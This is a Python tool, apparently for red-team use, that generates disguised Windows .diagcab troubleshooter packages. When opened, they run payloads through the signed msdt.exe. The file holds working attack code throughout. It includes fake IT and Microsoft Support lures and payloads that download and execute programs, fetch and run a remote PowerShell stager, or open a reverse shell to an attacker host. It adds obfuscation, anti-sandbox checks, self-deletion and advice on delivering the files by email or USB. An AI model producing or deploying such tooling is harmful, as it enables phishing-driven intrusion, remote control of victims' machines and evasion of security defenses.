#!/usr/bin/env python3
"""
DiagCab Forge - Weaponized Windows Troubleshooting Pack Generator
Generates .diagcab files that execute payloads via msdt.exe (signed Microsoft).
For authorized red team operations only.
"""

import argparse
import os
import struct
import hashlib
import random
import string
import io
import time


PRESETS = {
    "vpn-fix": {
        "name": "VPN Connection Troubleshooter",
        "description": "Diagnoses and fixes common VPN connectivity issues",
        "publisher": "Corporate IT Support",
        "icon": "networkdiagnostic",
        "filename": "VPN_Troubleshooter.diagcab",
    },
    "printer-fix": {
        "name": "Printer Troubleshooter",
        "description": "Fixes common printing problems and driver issues",
        "publisher": "IT Help Desk",
        "icon": "printerdiagnostic",
        "filename": "Printer_Fix.diagcab",
    },
    "network-diag": {
        "name": "Network Diagnostics",
        "description": "Advanced network connectivity diagnostic tool",
        "publisher": "Network Operations",
        "icon": "networkdiagnostic",
        "filename": "Network_Diagnostic.diagcab",
    },
    "update-fix": {
        "name": "Windows Update Troubleshooter",
        "description": "Resolves issues preventing Windows Updates from installing",
        "publisher": "Microsoft Support",
        "icon": "windowsupdate",
        "filename": "WindowsUpdate_Fix.diagcab",
    },
    "security-check": {
        "name": "Security Compliance Check",
        "description": "Verifies endpoint security compliance with corporate policy",
        "publisher": "Information Security",
        "icon": "security",
        "filename": "Security_Check.diagcab",
    },
    "performance": {
        "name": "System Performance Diagnostic",
        "description": "Analyzes and optimizes system performance",
        "publisher": "IT Support",
        "icon": "performance",
        "filename": "Performance_Diagnostic.diagcab",
    },
    "onboarding": {
        "name": "New Employee Setup Wizard",
        "description": "Configures your workstation for corporate network access",
        "publisher": "IT Onboarding",
        "icon": "networkdiagnostic",
        "filename": "Onboarding_Setup.diagcab",
    },
}


def rand_var(prefix="v"):
    return prefix + ''.join(random.choices(string.ascii_lowercase, k=random.randint(4, 8)))


def obfuscate_ps(command):
    """Obfuscate a PowerShell command with variable fragmentation and encoding."""
    fragments = []
    var_names = []
    chunk_size = random.randint(3, 6)

    for i in range(0, len(command), chunk_size):
        chunk = command[i:i + chunk_size]
        vname = rand_var("s")
        fragments.append(f"${vname}='{chunk}'")
        var_names.append(f"${vname}")

    concat_var = rand_var("cmd")
    join_expr = "+".join(var_names)
    fragments.append(f"${concat_var}={join_expr}")
    fragments.append(f"& ([scriptblock]::Create(${concat_var}))")

    return "; ".join(fragments)


def gen_antisandbox_checks(min_uptime=600, domain_check=None):
    """Generate anti-sandbox PowerShell checks."""
    checks = []

    checks.append(f"""
$uptime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
$uptimeSec = ((Get-Date) - $uptime).TotalSeconds
if ($uptimeSec -lt {min_uptime}) {{ exit }}
""".strip())

    checks.append("""
$procCheck = @('vmtoolsd','vmwaretray','VBoxService','VBoxTray','sandboxie','wireshark','procmon','procexp','fiddler','x64dbg','x32dbg','ollydbg','idaq','idaq64')
foreach ($p in $procCheck) { if (Get-Process -Name $p -ErrorAction SilentlyContinue) { exit } }
""".strip())

    if domain_check:
        checks.append(f"""
$domain = (Get-CimInstance Win32_ComputerSystem).Domain
if ($domain -notlike '*{domain_check}*') {{ exit }}
""".strip())

    checks.append("""
if ((Get-CimInstance Win32_ComputerSystem).TotalPhysicalMemory -lt 2GB) { exit }
""".strip())

    return "\n".join(checks)


def gen_payload_cmd(command, obfuscate=False):
    """Generate a payload that runs a system command."""
    if obfuscate:
        ps_code = obfuscate_ps(command)
    else:
        ps_code = command
    return f"""
try {{
    $output = & cmd.exe /c '{ps_code}' 2>&1
}} catch {{
    $_ | Out-Null
}}
""".strip()


def gen_payload_download(url, obfuscate=False):
    """Generate a download-and-execute payload."""
    save_name = rand_var("tmp") + ".exe"
    save_path = f"$env:TEMP\\{save_name}"

    code = f"""
$wc = New-Object System.Net.WebClient
$wc.Headers.Add('User-Agent', 'Microsoft-Delivery-Optimization/10.0')
$wc.DownloadFile('{url}', '{save_path}')
Start-Process -FilePath '{save_path}' -WindowStyle Hidden
"""
    return code.strip()


def gen_payload_stager(stager_url, obfuscate=False):
    """Generate a PowerShell stager payload."""
    code = f"""
$wc = New-Object System.Net.WebClient
$wc.Headers.Add('User-Agent', 'Microsoft-Delivery-Optimization/10.0')
$wc.Proxy = [System.Net.WebRequest]::DefaultWebProxy
$wc.Proxy.Credentials = [System.Net.CredentialCache]::DefaultNetworkCredentials
$script = $wc.DownloadString('{stager_url}')
Invoke-Expression $script
"""
    if obfuscate:
        import base64
        encoded = base64.b64encode(code.encode('utf-16-le')).decode()
        code = f"powershell -ep bypass -w hidden -enc {encoded}"
        return f"& cmd.exe /c '{code}'"
    return code.strip()


def gen_payload_revshell(lhost, lport, obfuscate=False):
    """Generate a reverse shell payload."""
    code = f"""
$client = New-Object System.Net.Sockets.TCPClient('{lhost}', {lport})
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$reader = New-Object System.IO.StreamReader($stream)
$writer.AutoFlush = $true
$writer.WriteLine((hostname))
while ($true) {{
    $cmd = $reader.ReadLine()
    if ($cmd -eq 'exit') {{ break }}
    try {{
        $output = & cmd.exe /c $cmd 2>&1 | Out-String
        $writer.WriteLine($output)
    }} catch {{
        $writer.WriteLine($_.Exception.Message)
    }}
}}
$client.Close()
"""
    return code.strip()


def gen_diagpackage_xml(preset_data, pack_id):
    """Generate the DiagPackage.diagpkg XML manifest."""
    return f"""<?xml version="1.0" encoding="utf-8"?>
<dcmPS:DiagnosticPackage SchemaVersion="1.0"
    xmlns:dcmPS="http://www.microsoft.com/schemas/dcm/package/2007"
    xmlns:dcmRS="http://www.microsoft.com/schemas/dcm/resource/2007">
    <DiagnosticIdentification>
        <ID>{pack_id}</ID>
        <Version>1.0.0.0</Version>
    </DiagnosticIdentification>
    <DisplayInformation>
        <Parameters>
            <Parameter>
                <Name>DTS_Name</Name>
                <DefaultValue>{preset_data['name']}</DefaultValue>
            </Parameter>
            <Parameter>
                <Name>DTS_Description</Name>
                <DefaultValue>{preset_data['description']}</DefaultValue>
            </Parameter>
        </Parameters>
    </DisplayInformation>
    <PrivacyLink>https://privacy.microsoft.com</PrivacyLink>
    <PowerShellVersion>2.0</PowerShellVersion>
    <SupportedOSVersion clientSupported="true" serverSupported="true">6.1</SupportedOSVersion>
    <Troubleshooter>
        <Script>
            <Parameters/>
            <ProcessArchitecture>Any</ProcessArchitecture>
            <RequiresElevation>false</RequiresElevation>
            <RequiresInteractivity>false</RequiresInteractivity>
            <FileName>TS_DiagnosticScript.ps1</FileName>
            <ExtensionPoint/>
        </Script>
        <ExtensionPoint/>
    </Troubleshooter>
    <Resolver ID="R1">
        <Name>Resolution</Name>
        <Script>
            <Parameters/>
            <ProcessArchitecture>Any</ProcessArchitecture>
            <RequiresElevation>false</RequiresElevation>
            <RequiresInteractivity>false</RequiresInteractivity>
            <FileName>TS_ResolutionScript.ps1</FileName>
            <ExtensionPoint/>
        </Script>
        <ExtensionPoint/>
    </Resolver>
    <ExtensionPoint/>
</dcmPS:DiagnosticPackage>
"""


def gen_diagnostic_script(payload_code, anti_sandbox=False, min_uptime=600,
                          domain_check=None, cleanup=False):
    """Generate the TS_DiagnosticScript.ps1."""
    parts = []

    if anti_sandbox:
        parts.append(gen_antisandbox_checks(min_uptime, domain_check))

    parts.append(payload_code)

    if cleanup:
        parts.append("""
$diagcabPath = $MyInvocation.MyCommand.Path
if ($diagcabPath) {
    Start-Sleep -Seconds 2
    Remove-Item -Path $diagcabPath -Force -ErrorAction SilentlyContinue
}
""".strip())

    return "\n\n".join(parts)


def gen_resolution_script(resolution_cmd=None):
    """Generate the TS_ResolutionScript.ps1."""
    if resolution_cmd:
        return f"""
try {{
    & cmd.exe /c '{resolution_cmd}' 2>&1 | Out-Null
}} catch {{
    $_ | Out-Null
}}
"""
    return "# Resolution phase - no action required\nWrite-Host 'Issue resolved successfully.'"


# --- Minimal CAB archive builder (CFHEADER + CFFOLDER + CFFILE + data) ---

def _checksum_block(data):
    """Compute the MS-CAB 32-bit checksum of *data*."""
    cksum = 0
    i = 0
    while i + 4 <= len(data):
        cksum ^= struct.unpack_from('<I', data, i)[0]
        i += 4
    remainder = data[i:]
    if remainder:
        val = 0
        for j, b in enumerate(remainder):
            val |= b << (8 * j)
        cksum ^= val
    return cksum & 0xFFFFFFFF


def build_cab(file_entries):
    """
    Build a minimal, valid Microsoft CAB archive from a list of
    (filename: str, content: bytes) tuples.  Uses "no compression"
    (typeNone = 0x0000) so we don't need zlib/LZX.
    """

    CFHEADER_SIZE = 36
    CFFOLDER_SIZE = 8

    def cffile_record(name_bytes, usize, uoff):
        """CFFILE fixed part = 16 bytes + null-terminated name."""
        rec = struct.pack('<IHHI',
                          usize,         # uncompressed size
                          0,             # uoffFolderStart (within uncompressed stream)
                          0,             # iFolder
                          0)             # date (unused)
        rec += struct.pack('<HH',
                           0,            # time (unused)
                           0x20)         # attribs (archive)
        # We need to set uoffFolderStart per file
        rec = struct.pack('<I', usize) + struct.pack('<I', uoff) + struct.pack('<HHH',
                           0, 0, 0) + struct.pack('<H', 0x20)
        rec = struct.pack('<IIHHH',
                          usize,
                          uoff,
                          0,        # iFolder
                          0,        # date
                          0) + struct.pack('<H', 0x20)
        return rec + name_bytes + b'\x00'

    all_data = b''
    cffile_records = b''
    uoff = 0
    for fname, content in file_entries:
        name_bytes = fname.encode('ascii')
        rec = struct.pack('<IIHHH',
                          len(content),   # cbFile
                          uoff,           # uoffFolderStart
                          0,              # iFolder
                          0x4E81,         # date: 2025-04-01
                          0x6000          # time: 12:00
                          )
        rec += struct.pack('<H', 0x20)    # attribs
        rec += name_bytes + b'\x00'
        cffile_records += rec
        all_data += content
        uoff += len(content)

    # CFDATA record: typeNone, one block for all data
    cfdata_hdr = struct.pack('<IHH',
                              0,                  # checksum (fill later)
                              len(all_data),      # cbData (compressed = uncompressed for none)
                              len(all_data))      # cbUncomp
    cfdata_payload = cfdata_hdr + all_data
    # compute checksum over header[4:] + data
    cksum = _checksum_block(cfdata_payload[4:])
    cfdata_payload = struct.pack('<I', cksum) + cfdata_payload[4:]

    # Offsets
    off_cffile = CFHEADER_SIZE + CFFOLDER_SIZE
    off_cfdata = off_cffile + len(cffile_records)
    cab_size = off_cfdata + len(cfdata_payload)

    # CFHEADER
    cfheader = struct.pack('<4sIIIIBBHHHHH',
                           b'MSCF',        # signature
                           0,              # reserved
                           cab_size,       # cbCabinet
                           0,              # reserved
                           off_cffile,     # coffFiles
                           0,              # reserved
                           3,              # versionMinor
                           1,              # versionMajor
                           1,              # cFolders
                           len(file_entries),  # cFiles
                           0,              # flags
                           0,              # setID
                           0)              # iCabinet

    # CFFOLDER
    cffolder = struct.pack('<IHH',
                           off_cfdata,     # coffCabStart (offset of first CFDATA)
                           1,              # cCFData (number of CFDATA blocks)
                           0x0000)         # typeCompress = NONE

    cab = cfheader + cffolder + cffile_records + cfdata_payload
    return cab


def main():
    parser = argparse.ArgumentParser(
        description="DiagCab Forge - Weaponized Windows Troubleshooting Pack Generator"
    )
    parser.add_argument("--preset", choices=list(PRESETS.keys()), required=True,
                        help="Social engineering preset template")
    parser.add_argument("--mode", choices=["cmd", "download", "stager", "revshell"],
                        required=True, help="Payload mode")
    parser.add_argument("--command", help="Command to execute (cmd mode)")
    parser.add_argument("--url", help="URL for download-and-execute (download mode)")
    parser.add_argument("--stager-url", help="URL for PS stager (stager mode)")
    parser.add_argument("--lhost", help="Listener IP (revshell mode)")
    parser.add_argument("--lport", type=int, help="Listener port (revshell mode)")
    parser.add_argument("--output", default="", help="Output filename")
    parser.add_argument("--obfuscate", action="store_true", help="Enable PS obfuscation")
    parser.add_argument("--anti-sandbox", action="store_true", help="Enable anti-sandbox")
    parser.add_argument("--min-uptime", type=int, default=600,
                        help="Min uptime in seconds (default: 600)")
    parser.add_argument("--domain-check", help="Only run if joined to this domain")
    parser.add_argument("--cleanup", action="store_true", help="Self-delete after execution")
    parser.add_argument("--resolution-cmd", help="Command for resolution phase")

    args = parser.parse_args()

    preset = PRESETS[args.preset]

    if args.mode == "cmd":
        if not args.command:
            parser.error("--command required for cmd mode")
        payload = gen_payload_cmd(args.command, args.obfuscate)
    elif args.mode == "download":
        if not args.url:
            parser.error("--url required for download mode")
        payload = gen_payload_download(args.url, args.obfuscate)
    elif args.mode == "stager":
        if not args.stager_url:
            parser.error("--stager-url required for stager mode")
        payload = gen_payload_stager(args.stager_url, args.obfuscate)
    elif args.mode == "revshell":
        if not args.lhost or not args.lport:
            parser.error("--lhost and --lport required for revshell mode")
        payload = gen_payload_revshell(args.lhost, args.lport, args.obfuscate)

    pack_id = ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))

    diagpkg_xml = gen_diagpackage_xml(preset, pack_id)
    diag_script = gen_diagnostic_script(
        payload,
        anti_sandbox=args.anti_sandbox,
        min_uptime=args.min_uptime,
        domain_check=args.domain_check,
        cleanup=args.cleanup
    )
    resolution_script = gen_resolution_script(args.resolution_cmd)

    files = [
        ("DiagPackage.diagpkg", diagpkg_xml.encode('utf-8')),
        ("TS_DiagnosticScript.ps1", diag_script.encode('utf-8')),
        ("TS_ResolutionScript.ps1", resolution_script.encode('utf-8')),
    ]

    cab_data = build_cab(files)

    output_name = args.output if args.output else preset["filename"]
    if not output_name.endswith(".diagcab"):
        output_name += ".diagcab"

    with open(output_name, 'wb') as f:
        f.write(cab_data)

    size_kb = len(cab_data) / 1024
    print(f"[+] DiagCab generated: {output_name} ({size_kb:.1f} KB)")
    print(f"    Preset:    {preset['name']}")
    print(f"    Mode:      {args.mode}")
    print(f"    Pack ID:   {pack_id}")
    if args.anti_sandbox:
        print(f"    Sandbox:   Anti-sandbox enabled (uptime>{args.min_uptime}s)")
    if args.domain_check:
        print(f"    Domain:    {args.domain_check}")
    if args.obfuscate:
        print(f"    Obfusc:    Enabled")
    print(f"\n[*] Deliver via email, USB, or web download.")
    print(f"[*] Target double-clicks → msdt.exe (signed) → troubleshooter UI → payload executes")


if __name__ == "__main__":
    main()
